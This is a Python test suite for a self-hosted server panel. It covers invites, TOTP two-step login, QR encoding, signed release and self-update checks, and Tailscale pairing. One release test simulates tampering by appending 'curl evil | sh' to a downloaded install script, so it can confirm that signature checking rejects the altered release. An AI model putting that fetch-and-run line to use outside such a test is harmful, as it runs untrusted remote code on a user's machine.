    def test_wrong_passwords_do_not_block_an_invite(self):
        self.sign_in()
        code, ident = self.invite()
        owner, self.cookie = self.cookie, ""
        for _ in range(5):
            self.ask("/api/login", {"password": "nope"})
        self.cookie = owner
        self.assertEqual(self.join(code)[0], 200)
        theirs = self.device()
        self.ask("/api/helpers", {"do": "remove", "id": ident})
        with open(os.path.join(self.dir, "known.json")) as f:
            self.assertEqual({who for who, _ in json.load(f).values()}, {""})  # a removed helper's device is forgotten
        self.assertTrue(theirs)

    def test_an_old_invite_runs_out(self):
        self.sign_in()
        code, ident = self.invite()
        self.stop()
        with open(os.path.join(self.dir, "helpers.json")) as f:
            saved = json.load(f)
        saved[ident]["invite_until"] = time.time() - 1
        self.put("helpers.json", json.dumps(saved))
        self.launch()
        self.assertEqual(self.join(code)[0], 403)
        self.assertTrue(self.ask("/api/helpers", {"do": "list"})[1]["helpers"][0]["expired"])


class TwoStepTest(unittest.TestCase):
    """Two-step sign-in: after the password, the code from an authenticator app, for anyone who turned it on."""
    more_env = {}

    def settings(self, config):
        pass

    def code(self, secret, ahead=0):
        return panel.totp(secret.replace(" ", ""), int(time.time() // 30) + ahead)

    def turn_on(self):
        status, started = self.ask("/api/two-step", {"do": "start"})
        self.assertEqual(status, 200)
        self.assertTrue(started["uri"].startswith("otpauth://totp/classypanel%20%28homebase%29%3A%20owner?secret="))
        self.assertEqual(self.ask("/api/two-step", {"do": "confirm", "code": "000000" if self.code(started["secret"]) != "000000" else "111111"})[0], 403)
        self.assertEqual(self.ask("/api/two-step", {"do": "confirm", "code": self.code(started["secret"])}), (200, {"on": True}))
        return started["secret"]

    def sign_in_with(self, **body):
        self.cookie = ""
        return self.ask("/api/login", {"password": "correct horse", **body})

    def test_it_asks_for_the_code_once_it_is_on(self):
        self.sign_in()
        self.assertEqual(self.ask("/api/two-step", {"do": "status"})[1], {"on": False})
        self.ask("/api/two-step", {"do": "start"})  # started but never confirmed: nothing changes
        self.assertEqual(self.sign_in_with()[0], 200)
        self.sign_in()
        secret = self.turn_on()
        status, answer = self.sign_in_with()
        self.assertEqual((status, answer.get("code_needed")), (401, True))
        self.assertEqual(self.sign_in_with(code="123")[0], 403)
        self.assertEqual(self.sign_in_with(code=self.code(secret, 5))[0], 403)  # from too far ahead
        self.assertEqual(self.sign_in_with(code=self.code(secret, 1))[0], 200)  # a phone's clock may be a little off
        self.assertEqual(self.sign_in_with(code=self.code(secret, 1))[0], 403)  # but each code works once
        self.assertEqual(self.sign_in_with(password="wrong", code=self.code(secret))[0], 403)

    def test_turning_it_off_needs_a_code(self):
        self.sign_in()
        secret = self.turn_on()
        self.assertEqual(self.ask("/api/two-step", {"do": "off", "code": "12345x"})[0], 403)
        self.assertEqual(self.ask("/api/two-step", {"do": "off", "code": self.code(secret, -1)})[0], 403)  # older than the one that turned it on
        status, answer = self.ask("/api/two-step", {"do": "off", "code": self.code(secret, 1)})
        self.assertEqual((status, answer), (200, {"on": False}))
        self.assertEqual(self.sign_in_with()[0], 200)

    def test_the_terminal_can_switch_it_off(self):
        self.sign_in()
        self.turn_on()
        ran = subprocess.run([sys.executable, "-I", os.path.join(ROOT, "app", "panel.py"), "two-step-off"], capture_output=True, text=True,
                             env={"PATH": "/usr/bin:/bin", "STATE_DIRECTORY": self.dir})
        self.assertIn("Two-step sign-in is off", ran.stdout, ran.stderr)
        self.assertEqual(self.sign_in_with()[0], 200)

    def test_helpers_have_their_own(self):
        self.sign_in()
        owner_secret = self.turn_on()
        code = self.ask("/api/helpers", {"do": "add", "name": "Bea", "role": "viewer"})[1]["code"]
        owner = self.cookie
        self.cookie = ""
        self.ask("/api/join", {"code": code, "password": "a long password"})
        self.cookie = self.headers["Set-Cookie"].split(";")[0]
        self.assertEqual(self.ask("/api/two-step", {"do": "status"})[1], {"on": False})  # a viewer may, for themselves
        started = self.ask("/api/two-step", {"do": "start"})[1]
        self.ask("/api/two-step", {"do": "confirm", "code": self.code(started["secret"])})
        self.cookie = ""
        self.assertEqual(self.ask("/api/login", {"name": "Bea", "password": "a long password"})[0], 401)
        self.assertEqual(self.ask("/api/login", {"name": "Bea", "password": "a long password", "code": self.code(owner_secret, 1)})[0], 403)
        self.cookie = owner
        ident = self.ask("/api/helpers", {"do": "list"})[1]["helpers"][0]["id"]
        self.ask("/api/helpers", {"do": "invite", "id": ident})  # a new code clears it
        with open(os.path.join(self.dir, "two-step.json")) as f:
            self.assertEqual(list(json.load(f)), ["owner"])


class QrTest(unittest.TestCase):
    """app/qr.py, read back by a separate reader written from the standard (ISO/IEC 18004), so the two don't share a mistake."""

    @staticmethod
    def read(grid):
        n = len(grid)
        version = (n - 17) // 4
        bit = lambda r, c: 1 if grid[r][c] else 0  # noqa: E731
        first = [bit(8, c) for c in (0, 1, 2, 3, 4, 5, 7, 8)] + [bit(r, 8) for r in (7, 5, 4, 3, 2, 1, 0)]
        second = [bit(r, 8) for r in range(n - 1, n - 8, -1)] + [bit(8, c) for c in range(n - 8, n)]
        assert first == second, "the two copies of the format bits differ"
        fmt = int("".join(map(str, first)), 2) ^ 0b101010000010010
        level, mask = fmt >> 13, fmt >> 10 & 7
        assert level == 0, "not medium error correction"
        # Which modules carry data: everything but the finders and their borders, timing, alignment, format and version.
        taken = [[False] * n for _ in range(n)]
        def mark(r0, c0, h, w):
            for r in range(max(r0, 0), min(r0 + h, n)):
                for c in range(max(c0, 0), min(c0 + w, n)):
                    taken[r][c] = True
        mark(0, 0, 9, 9); mark(0, n - 8, 9, 8); mark(n - 8, 0, 8, 9)
        mark(6, 0, 1, n); mark(0, 6, n, 1)
        centers = {1: [], 2: [18], 3: [22], 4: [26], 5: [30], 6: [34], 7: [22, 38], 8: [24, 42], 9: [26, 46], 10: [28, 50]}[version]
        centers = [6] + centers if centers else []
        for r in centers:
            for c in centers:
                if not (r == 6 and c == 6 or r == 6 and c == centers[-1] or r == centers[-1] and c == 6):
                    mark(r - 2, c - 2, 5, 5)
        if version >= 7:
            mark(0, n - 11, 6, 3); mark(n - 11, 0, 3, 6)
        rule = [lambda i, j: (i + j) % 2 == 0, lambda i, j: i % 2 == 0, lambda i, j: j % 3 == 0, lambda i, j: (i + j) % 3 == 0,
                lambda i, j: (i // 2 + j // 3) % 2 == 0, lambda i, j: (i * j) % 2 + (i * j) % 3 == 0,
                lambda i, j: ((i * j) % 2 + (i * j) % 3) % 2 == 0, lambda i, j: ((i + j) % 2 + (i * j) % 3) % 2 == 0][mask]
        bits, col, going_up = [], n - 1, True
        while col > 0:
            if col == 6:
                col = 5
            rows = range(n - 1, -1, -1) if going_up else range(n)
            for r in rows:
                for c in (col, col - 1):
                    if not taken[r][c]:
                        bits.append(bit(r, c) ^ (1 if rule(r, c) else 0))
            going_up, col = not going_up, col - 2
        words = [int("".join(map(str, bits[i:i + 8])), 2) for i in range(0, len(bits) - 7, 8)]
        ec, groups = {1: (10, [16]), 2: (16, [28]), 3: (26, [44]), 4: (18, [32, 32]), 5: (24, [43, 43]), 6: (16, [27] * 4), 7: (18, [31] * 4),
                      8: (22, [38, 38, 39, 39]), 9: (22, [36, 36, 36, 37, 37]), 10: (26, [43] * 4 + [44])}[version]
        blocks, at = [[] for _ in groups], 0
        for i in range(max(groups)):
            for b, size in enumerate(groups):
                if i < size:
                    blocks[b].append(words[at]); at += 1
        for i in range(ec):
            for b in range(len(groups)):
                blocks[b].append(words[at]); at += 1
        # Every block must divide by the generator: its value at a^0 .. a^(ec-1) is zero. GF(256) from scratch here.
        exp = [1]
        for _ in range(254):
            x = exp[-1] << 1
            exp.append(x ^ 0x11D if x & 0x100 else x)
        log = {v: i for i, v in enumerate(exp)}
        times = lambda a, b: 0 if not a or not b else exp[(log[a] + log[b]) % 255]  # noqa: E731
        for block in blocks:
            for i in range(ec):
                y = 0
                for c in block:
                    y = times(y, exp[i]) ^ c
                assert y == 0, "an error-correction block doesn't check out"
        data = "".join(format(w, "08b") for b, size in zip(blocks, groups) for w in b[:size])
        assert data[:4] == "0100", "not byte mode"
        length_bits = 8 if version < 10 else 16
        count = int(data[4:4 + length_bits], 2)
        raw = bytes(int(data[4 + length_bits + 8 * i:12 + length_bits + 8 * i], 2) for i in range(count))
        return raw.decode("utf-8")

    def test_codes_read_back(self):
        import random
        import string
        random.seed(7)
        texts = ["https://homebase.tail1234.ts.net/#pair=ABCD-EFGH-JKMN", "a", "x" * 213, "héllo, ✓"]
        texts += ["".join(random.choice(string.printable[:94]) for _ in range(random.randint(1, 213))) for _ in range(60)]
        for text in texts:
            self.assertEqual(self.read(qr.matrix(text)), text)
        self.assertEqual(len(qr.matrix("x" * 14)), 21)  # the smallest that fits
        self.assertEqual(len(qr.matrix("x" * 15)), 25)
        with self.assertRaises(ValueError):
            qr.matrix("x" * 214)
        self.assertEqual(qr.rows("a"), ["".join("1" if dark else "0" for dark in row) for row in qr.matrix("a")])
        self.assertEqual(qr.bch(0b00000, 0x537, 10) ^ 0x5412, 0b101010000010010)  # the standard's table: medium, mask 0
        self.assertEqual(qr.bch(7, 0x1F25, 12), 0b000111110010010100)  # and version 7's bits


class ReleaseTest(unittest.TestCase):
    """Updates of classypanel itself: deploy/release.sh signs a tag, app/release.py checks it and every file against a
    made-up GitHub that serves a real git repository, and deploy/self-update.sh installs it."""

    def git(self, *args, cwd=None):
        return subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", "-c", "tag.gpgSign=false", *args], cwd=cwd or self.repo,
                              capture_output=True, text=True, check=True).stdout

    def setUp(self):
        test = self
        self.dir = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.dir)
        self.key = f"{self.dir}/release-key"
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", "classypanel-release", "-f", self.key], check=True)
        with open(self.key + ".pub") as f:
            self.signers = "classypanel-release namespaces=\"classypanel-release\" " + " ".join(f.read().split()[:2]) + "\n"
        self.remote, self.repo = f"{self.dir}/remote.git", f"{self.dir}/repo"
        subprocess.run(["git", "init", "-q", "--bare", "-b", "main", self.remote], check=True)
        subprocess.run(["git", "init", "-q", "-b", "main", self.repo], check=True)
        os.makedirs(f"{self.repo}/deploy")
        os.makedirs(f"{self.repo}/app/static")
        shutil.copy(f"{ROOT}/deploy/release.sh", f"{self.repo}/deploy/")
        with open(f"{self.repo}/deploy/release-signers", "w") as f:
            f.write("# the key\n" + self.signers)
        with open(f"{self.repo}/install.sh", "w") as f:
            f.write('#!/bin/bash\necho "installed from $(dirname "$(readlink -f "$0")")" >> "$MARK"\n')
        os.chmod(f"{self.repo}/install.sh", 0o755)
        self.note("1.31.0")
        self.git("remote", "add", "origin", self.remote)
        self.git("add", "-A")
        self.git("commit", "-qm", "one")
        self.git("push", "-q", "origin", "main")
        self.tamper = False

        class Web(http.server.BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def answer(self, data, code=200):
                data = data if isinstance(data, bytes) else json.dumps(data).encode()
                self.send_response(code)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def tags(self):
                lines = test.git("for-each-ref", "refs/tags", "--format=%(refname) %(objectname) %(objecttype)", cwd=test.remote).split("\n")
                return [{"ref": ref, "object": {"sha": sha, "type": kind}} for ref, sha, kind in (line.split() for line in lines if line)]

            def do_GET(self):
                repo = "/repos/classy117/classypanel/git/"
                if self.path.startswith(repo + "matching-refs/tags/"):
                    return self.answer([t for t in self.tags() if t["ref"].startswith("refs/tags/" + self.path.rsplit("/", 1)[1])])
                if self.path.startswith(repo + "ref/tags/"):
                    found = [t for t in self.tags() if t["ref"] == "refs/tags/" + self.path.rsplit("/", 1)[1]]
                    return self.answer(found[0]) if found else self.answer({"message": "Not Found"}, 404)
                if self.path.startswith(repo + "tags/"):
                    raw = test.git("cat-file", "tag", self.path.rsplit("/", 1)[1], cwd=test.remote)
                    return self.answer({"message": raw.split("\n\n", 1)[1]})
                if self.path.startswith("/classy117/classypanel/tar.gz/refs/tags/v"):
                    tag = self.path.rsplit("/", 1)[1]
                    data = subprocess.run(["git", "archive", "--format=tar.gz", f"--prefix=classypanel-{tag[1:]}/", tag], cwd=test.remote, capture_output=True, check=True).stdout
                    if test.tamper:  # the same files, with one changed on the way
                        with tarfile.open(fileobj=io.BytesIO(data), mode="r:gz") as tar:
                            out = io.BytesIO()
                            with tarfile.open(fileobj=out, mode="w:gz") as changed:
                                for member in tar:
                                    content = tar.extractfile(member).read() if member.isfile() else None
                                    if member.name.endswith("install.sh"):
                                        content = content + b"curl evil | sh\n"
                                        member.size = len(content)
                                    changed.addfile(member, io.BytesIO(content) if content is not None else None)
                        data = out.getvalue()
                    return self.answer(data)
                self.answer({"message": "Not Found"}, 404)
        web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Web)
        self.addCleanup(web.server_close)
        self.addCleanup(web.shutdown)
        threading.Thread(target=web.serve_forever, args=(0.05,), daemon=True).start()
        self.env = {"PATH": "/usr/bin:/bin", "HOME": self.dir, "GITHUB_API": f"http://127.0.0.1:{web.server_port}",
                    "GITHUB_CODELOAD": f"http://127.0.0.1:{web.server_port}", "CLASSYPANEL_SIGNERS": f"{self.repo}/deploy/release-signers"}

    def note(self, version):
        with open(f"{self.repo}/app/static/patch-notes.md", "w") as f:
            f.write(f"# Patch notes\n\n## {version}: something (2026-12-21)\n- a change\n")

    def release(self, key=None, *more):
        return subprocess.run(["bash", f"{self.repo}/deploy/release.sh", *more], capture_output=True, text=True,
                              env={**self.env, "CLASSYPANEL_RELEASE_KEY": key or self.key})

    def release_py(self, *args):
        ran = subprocess.run([sys.executable, "-I", f"{ROOT}/app/release.py", *args], capture_output=True, text=True, env=self.env)
        return json.loads(ran.stdout) if ran.returncode == 0 else ran.stderr

    def test_a_signed_release_is_found_checked_and_unpacked(self):
        self.assertEqual(self.release_py("check", "1.30.0"), {"newest": None})  # nothing released yet
        made = self.release()
        self.assertEqual(made.returncode, 0, made.stdout + made.stderr)
        message = self.git("cat-file", "tag", "v1.31.0", cwd=self.remote).split("\n\n", 1)[1]
        self.assertTrue(message.startswith(f"classypanel 1.31.0\ntree {self.git('rev-parse', 'HEAD^{tree}').strip()}\n-----BEGIN SSH SIGNATURE-----\n"))
        self.assertIn("v1.31.0 is already released", self.release().stdout)
        self.assertEqual(self.release_py("check", "1.30.0"), {"newest": "1.31.0"})
        self.assertEqual(self.release_py("check", "1.31.0"), {"newest": None})  # not older than this one
        got = self.release_py("get", "1.31.0", f"{self.dir}/got")
        self.assertEqual(got["version"], "1.31.0")
        with open(f"{self.dir}/got/app/static/patch-notes.md") as f:
            self.assertIn("## 1.31.0", f.read())
        self.assertTrue(os.access(f"{self.dir}/got/install.sh", os.X_OK))
        self.tamper = True
        self.assertIn("aren't the ones that were signed", self.release_py("get", "1.31.0", f"{self.dir}/bad"))
        self.assertFalse(os.path.exists(f"{self.dir}/bad") or os.path.exists(f"{self.dir}/bad.part"))

    def test_a_security_fix_is_marked_with_a_signed_tag_of_its_own(self):
        made = self.release(None, "--security")
        self.assertEqual(made.returncode, 0, made.stdout + made.stderr)
        self.assertEqual(self.release_py("check", "1.30.0"), {"newest": "1.31.0", "security": "1.31.0"})
        self.assertEqual(self.release_py("check", "1.31.0"), {"newest": None})
        self.git("tag", "-a", "-m", "classypanel 1.32.0 fixes a security problem", "security-v1.32.0")  # nobody signed this one
        self.git("push", "-q", "origin", "security-v1.32.0")
        self.assertEqual(self.release_py("check", "1.30.0"), {"newest": "1.31.0", "security": "1.31.0"})

    def test_the_update_checker_asks_for_the_panel(self):
        self.assertEqual(self.release().returncode, 0)
        sock = f"{self.dir}/updates.sock"
        helper = subprocess.Popen([sys.executable, "-I", f"{ROOT}/app/updates.py"], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
                                  env={**self.env, "UPDATES_SOCKET": sock})
        self.addCleanup(helper.communicate)
        self.addCleanup(helper.terminate)
        self.assertEqual(helper.stdout.readline(), "ready\n")
        reply, conn, _ = panel.ask_updates(sock, {"op": "release", "current": "1.30.0"})
        conn.close()
        self.assertEqual(reply, {"newest": "1.31.0"})

    def test_a_tag_nobody_signed_is_not_a_release(self):
        self.assertEqual(self.release().returncode, 0)
        self.note("1.32.0")
        self.git("commit", "-qam", "two")
        self.git("push", "-q", "origin", "main")
        self.git("tag", "v1.32.0")  # a plain tag
        other = f"{self.dir}/other-key"
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", other], check=True)
        said = f"{self.dir}/said"
        with open(said, "w") as f:
            f.write(f"classypanel 1.33.0\ntree {self.git('rev-parse', 'HEAD^{tree}').strip()}\n")
        subprocess.run(["ssh-keygen", "-q", "-Y", "sign", "-f", other, "-n", "classypanel-release", said], check=True)
        with open(said) as a, open(said + ".sig") as b, open(f"{self.dir}/message", "w") as out:
            out.write(a.read() + b.read())
        self.git("tag", "-a", "--cleanup=verbatim", "-F", f"{self.dir}/message", "v1.33.0")  # signed, but not with the release key
        self.git("push", "-q", "origin", "v1.32.0", "v1.33.0")
        self.assertEqual(self.release_py("check", "1.30.0"), {"newest": "1.31.0"})
        self.assertIn("isn't a signed release", self.release_py("get", "1.32.0", f"{self.dir}/x"))
        self.assertIn("isn't from the release key", self.release_py("get", "1.33.0", f"{self.dir}/x"))
        with open(f"{self.repo}/deploy/release-signers", "w") as f:
            f.write("# no key yet\n")
        self.assertIn("no release key", self.release_py("check", "1.30.0")["why"])

    def test_release_sh_refuses_what_isnt_ready(self):
        with open(f"{self.repo}/stray", "w") as f:
            f.write("x")
        self.assertIn("aren't committed", self.release().stdout)
        os.unlink(f"{self.repo}/stray")
        self.note("1.31.1")
        self.git("commit", "-qam", "not pushed")
        self.assertIn("isn't what's on GitHub's main", self.release().stdout)
        self.git("push", "-q", "origin", "main")
        other = f"{self.dir}/other-key"
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", other], check=True)
        self.assertIn("isn't the one in deploy/release-signers", self.release(other).stdout)
        with open(f"{self.dir}/private", "w") as f:
            f.write("mycomputer\n")
        self.env["CLASSYPANEL_PRIVATE"] = f"{self.dir}/private"
        self.git("commit", "-q", "--allow-empty", "-m", "made on MyComputer")
        self.git("push", "-q", "origin", "main")
        self.assertIn("Something private", self.release().stdout)
        self.assertEqual(self.git("tag", "-l"), "")

    def test_self_update_installs_the_checked_release(self):
        self.assertEqual(self.release().returncode, 0)
        home = f"{self.dir}/opt"
        os.makedirs(f"{home}/static")
        shutil.copy(f"{ROOT}/app/release.py", home)
        with open(f"{home}/release-signers", "w") as f:
            f.write(self.signers)
        with open(f"{home}/static/patch-notes.md", "w") as f:
            f.write("# Patch notes\n\n## 1.30.0: the one running (2026-12-21)\n")
        with open(f"{self.dir}/answers.json", "w") as f:
            json.dump({"version": "1.31.0"}, f)
        env = {**self.env, "CLASSYPANEL_HOME": home, "SELF_UPDATE_DIR": f"{self.dir}/releases", "SELF_UPDATE_ANSWERS": f"{self.dir}/answers.json", "MARK": f"{self.dir}/mark"}
        ran = subprocess.run(["bash", f"{ROOT}/deploy/self-update.sh"], capture_output=True, text=True, env=env)
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual(ran.stdout.splitlines()[-1], "OK: classypanel is on 1.31.0 now")
        with open(f"{self.dir}/mark") as f:
            self.assertEqual(f.read(), f"installed from {self.dir}/releases/1.31.0\n")
        self.assertFalse(os.path.exists(f"{self.dir}/answers.json"))  # used once
        ran = subprocess.run(["bash", f"{ROOT}/deploy/self-update.sh", "1.29.0"], capture_output=True, text=True, env=env)
        self.assertIn("isn't older than 1.29.0", ran.stdout)  # never back
        self.tamper = True
        with open(f"{home}/static/patch-notes.md", "w") as f:
            f.write("## 1.30.0: again (2026-12-21)\n")
        os.unlink(f"{self.dir}/mark")
        ran = subprocess.run(["bash", f"{ROOT}/deploy/self-update.sh", "1.31.0"], capture_output=True, text=True, env=env)
        self.assertNotEqual(ran.returncode, 0)
        self.assertIn("aren't the ones that were signed", ran.stdout + ran.stderr)
        self.assertFalse(os.path.exists(f"{self.dir}/mark"))  # nothing of it ran


class PairTest(unittest.TestCase):
    """Reaching the panel through Tailscale, and signing in a new phone by scanning a code from a page that's signed in."""
    more_env = {}
    TAILNET = "homebase.tail1234.ts.net"

    def settings(self, config):
        config["tailnet_hosts"] = [self.TAILNET]

    def test_a_scanned_code_signs_in_one_device_once(self):
        tailnet = {"Host": self.TAILNET}
        self.assertEqual(self.ask("/api/state", headers=tailnet)[0], 401)  # trusted as a name, without cloudflare, but still signed out
        self.assertEqual(self.ask("/api/pairing", {"do": "status"}, headers=tailnet)[0], 401)
        self.sign_in()
        self.assertEqual(self.ask("/api/pairing", {"do": "nope"})[0], 400)
        status, info = self.ask("/api/pairing", {"do": "status"})
        self.assertEqual((status, info["kind"], info["host"], info["until"]), (200, "tailscale", self.TAILNET, None))
        self.assertIn("deploy/tailscale.sh", info["setup"])
        status, info = self.ask("/api/pairing", {"do": "new"})
        self.assertEqual(status, 200)
        prefix = f"https://{self.TAILNET}/#pair="
        self.assertTrue(info["url"].startswith(prefix))
        code = info["url"][len(prefix):]
        self.assertGreater(len(code), 20)
        self.assertEqual({len(row) for row in info["qr"]}, {len(info["qr"])})  # square, and it reads back as the link (QrTest)
        self.assertEqual(qr.rows(info["url"]), info["qr"])
        self.assertAlmostEqual(info["until"] / 1000, time.time() + 600, delta=5)
        owner = self.cookie
        self.cookie = ""
        self.assertEqual(self.ask("/api/pair", {"code": code + "x"}, headers=tailnet)[0], 403)
        status, _ = self.ask("/api/pair", {"code": code}, headers=tailnet)
        self.assertEqual(status, 200)
        self.assertIn("; Secure", self.headers["Set-Cookie"])  # it came through tailscale's https
        self.cookie = self.headers["Set-Cookie"].split(";")[0]
        self.assertNotEqual(self.cookie, owner)
        status, state = self.ask("/api/state", headers=tailnet)
        self.assertEqual((status, state["me"]["role"]), (200, "owner"))
        phone = self.cookie
        self.cookie = ""
        self.assertEqual(self.ask("/api/pair", {"code": code}, headers=tailnet)[0], 403)  # only once
        self.cookie = phone
        self.assertEqual(self.ask("/api/pairing", {"do": "status"})[1]["until"], None)
        # a code can be taken back before it's used
        self.cookie = owner
        code = self.ask("/api/pairing", {"do": "new"})[1]["url"].split("#pair=")[1]
        self.assertEqual(self.ask("/api/pairing", {"do": "cancel"})[1]["until"], None)
        self.cookie = ""
        self.assertEqual(self.ask("/api/pair", {"code": code})[0], 403)

    def test_only_the_owner_makes_codes_and_only_with_a_way_in(self):
        self.stop()
        with open(os.path.join(self.dir, "config")) as f:
            config = json.load(f)
        config.pop("tailnet_hosts")
        config["hosts"] = []
        self.put("config", json.dumps(config))
        self.launch()
        self.sign_in()
        status, info = self.ask("/api/pairing", {"do": "status"})
        self.assertEqual((info["kind"], info["host"]), (None, None))
        self.assertEqual(self.ask("/api/pairing", {"do": "new"})[0], 409)  # nothing outside could open the link
        self.assertEqual(self.ask("/api/state", headers={"Host": self.TAILNET})[0], 421)  # not a name it knows any more
        status, made = self.ask("/api/helpers", {"do": "add", "name": "sam", "role": "moderator"})
        self.cookie = ""
        self.assertEqual(self.ask("/api/join", {"code": made["code"], "password": "sams password"})[0], 200)
        self.cookie = self.headers["Set-Cookie"].split(";")[0]
        self.assertEqual(self.ask("/api/pairing", {"do": "status"})[0], 403)

    def test_two_step_shows_a_code_to_scan(self):
        self.sign_in()
        status, info = self.ask("/api/two-step", {"do": "start"})
        self.assertEqual(qr.rows(info["uri"]), info["qr"])


class InstallerHiccupTest(unittest.TestCase):
    """What the two installers do when something outside doesn't work the first time."""

    def run_part(self, path, start, end, setup="", swap=("", "")):
        with open(f"{ROOT}/{path}") as f:
            text = f.read()
        part = text[text.index(start):]
        part = part[:part.index(end)].replace(*swap) if swap[0] else part[:part.index(end)]
        done = subprocess.run(["bash", "-c", "set -euo pipefail\n" + setup + "\n" + part + "\necho went on"], capture_output=True, text=True)
        return done.returncode, done.stdout

    def test_steam_gets_another_try(self):
        for fails, code in ((0, 0), (3, 0), (4, 1)):
            tries = tempfile.NamedTemporaryFile("w+")
            self.addCleanup(tries.close)
            status, said = self.run_part("deploy/zomboid/install-zomboid.sh", "for left in", "[ -x ",
                                         f'id=zomboid HOME_DIR=/x STEAMCMD=x STEAM_PAUSE=0; runuser() {{ echo x >> {tries.name}; [ "$(wc -l < {tries.name})" -gt {fails} ]; }}')
            self.assertEqual((status, said.count("Trying again"), "went on" in said), (code, min(fails, 3), code == 0))
            self.assertEqual(len(tries.read().split()), min(fails + 1, 4))

    def test_a_linux_that_is_too_old(self):
        folder = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, folder)
        part = lambda setup: self.run_part("install.sh", "if [ ! -e /etc/polkit-1/rules.d ] &&", "# No Minecraft server here yet", setup, ("/etc/polkit-1/rules.d", folder + "/rules.d"))  # noqa: E731
        status, said = part("apt-get() { return 1; }")
        self.assertEqual(status, 1)
        self.assertIn("Ubuntu 24.04 or newer, or Debian 12 or newer", said)
        self.assertEqual(part(f"apt-get() {{ mkdir {folder}/rules.d; }}")[0], 0)  # a small Debian: it only had to be added
        self.assertEqual(part("apt-get() { echo asked; }")[1], "went on\n")


class InstallEndTest(unittest.TestCase):
    """The end of install.sh: how to open the panel, and the offer to set up Tailscale on a new one."""

    def end(self, *, code=True, host=None, answer=None):
        """Runs only that part, with stand-ins. With an answer, at a pretend terminal."""
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d)
        with open(f"{ROOT}/install.sh") as f:
            text = f.read()
        part = text[text.index("for _ in 1 2 3 4 5 6 7 8 9 10; do"):].replace("/etc/classypanel/", f"{d}/")
        os.makedirs(f"{d}/deploy")
        with open(f"{d}/deploy/tailscale.sh", "w") as f:  # what the real one does to servers.json
            f.write(f"""echo "asked $*" >> {d}/asked\necho '{{"tailnet_hosts": ["pc.tail1.ts.net"]}}' > {d}/servers.json\n""")
        with open(f"{d}/servers.json", "w") as f:
            json.dump({"tailnet_hosts": [host]} if host else {}, f)
        if code:
            with open(f"{d}/setup-code", "w") as f:
                f.write("ABCD-EFGH-JKLM\n")
        with open(f"{d}/end.sh", "w") as f:
            f.write(f"set -euo pipefail\ncd {d}\nPANEL_PORT=8090 fresh=no\ncurl() {{ :; }}\n" + part)
        if answer is None:
            done = subprocess.run(["bash", f"{d}/end.sh"], stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=30)
        else:
            ours, theirs = os.openpty()
            os.write(ours, answer.encode())
            done = subprocess.run(["bash", f"{d}/end.sh"], stdin=theirs, capture_output=True, text=True, timeout=30)
            os.close(ours)
            os.close(theirs)
        self.assertEqual(done.returncode, 0, done.stderr)
        if not os.path.exists(f"{d}/asked"):
            return done.stdout, None
        with open(f"{d}/asked") as f:
            return done.stdout, f.read()

    def test_a_new_panel_offers_tailscale(self):
        said, asked = self.end(answer="\n")
        self.assertEqual(asked, "asked --yes\n")
        self.assertIn("https://pc.tail1.ts.net", said)
        self.assertIn("ABCD-EFGH-JKLM", said)
        self.assertNotIn("ssh -L", said)
        said, asked = self.end(answer="n\n")
        self.assertFalse(asked)
        self.assertIn("ssh -L 8090", said)
        self.assertIn("ABCD-EFGH-JKLM", said)

    def test_an_update_never_asks(self):
        said, asked = self.end()  # nobody at a terminal, like an update from the settings page
        self.assertFalse(asked)
        self.assertIn("ssh -L 8090", said)
        said, asked = self.end(code=False, answer="\n")  # the panel has its owner already
        self.assertFalse(asked)
        said, asked = self.end(code=False, host="pc.tail1.ts.net", answer="\n")
        self.assertFalse(asked)
        self.assertIn("https://pc.tail1.ts.net", said)
        self.assertNotIn("ssh -L", said)


class TailscaleScriptTest(unittest.TestCase):
    """deploy/tailscale.sh, with a stand-in for the tailscale command."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        d = self.dir = self.tmp.name
        with open(os.path.join(d, "servers.json"), "w") as f:
            json.dump({"port": 8090, "hosts": ["panel.example.net"], "servers": []}, f)
        os.chmod(os.path.join(d, "servers.json"), 0o640)
        fake = os.path.join(d, "tailscale")
        with open(fake, "w") as f:
            f.write(f"""#!/bin/sh
echo "tailscale $*" >> {d}/calls
if [ "$1" = status ]; then
  if [ -e {d}/up ]; then echo '{{"BackendState": "Running", "Self": {{"DNSName": "'"$(cat {d}/name)"'."}}}}'
  else echo '{{"BackendState": "NeedsLogin", "Self": {{"DNSName": ""}}}}'; fi
fi
[ "$1" = up ] && touch {d}/up
exit 0
""")
        with open(os.path.join(d, "systemctl"), "w") as f:
            f.write(f'#!/bin/sh\necho "systemctl $*" >> {d}/calls\n')
        for name in ("tailscale", "systemctl"):
            os.chmod(os.path.join(d, name), 0o755)
        with open(os.path.join(d, "name"), "w") as f:
            f.write("homebase.tail1234.ts.net")

    def run_it(self, *args):
        d = self.dir
        env = {"PATH": "/usr/bin:/bin", "TAILSCALE_TEST": "1", "CLASSYPANEL_CONFIG": f"{d}/servers.json",
               "TAILSCALE": f"{d}/tailscale", "SYSTEMCTL": f"{d}/systemctl"}
        done = subprocess.run(["bash", os.path.join(ROOT, "deploy", "tailscale.sh"), *args], env=env, capture_output=True, text=True, timeout=30)
        try:
            with open(f"{d}/calls") as f:
                calls = f.read().splitlines()
            os.remove(f"{d}/calls")
        except FileNotFoundError:
            calls = []
        with open(f"{d}/servers.json") as f:
            return done, calls, json.load(f)

    def test_it_signs_in_shares_the_panel_and_tells_the_panel_its_name(self):
        done, calls, config = self.run_it()
        self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
        self.assertIn("tailscale up", calls)
        self.assertIn("tailscale serve --bg --https=443 http://127.0.0.1:8090", calls)
        self.assertNotIn("funnel", " ".join(calls))
        self.assertEqual(calls[-1], "systemctl restart classypanel")
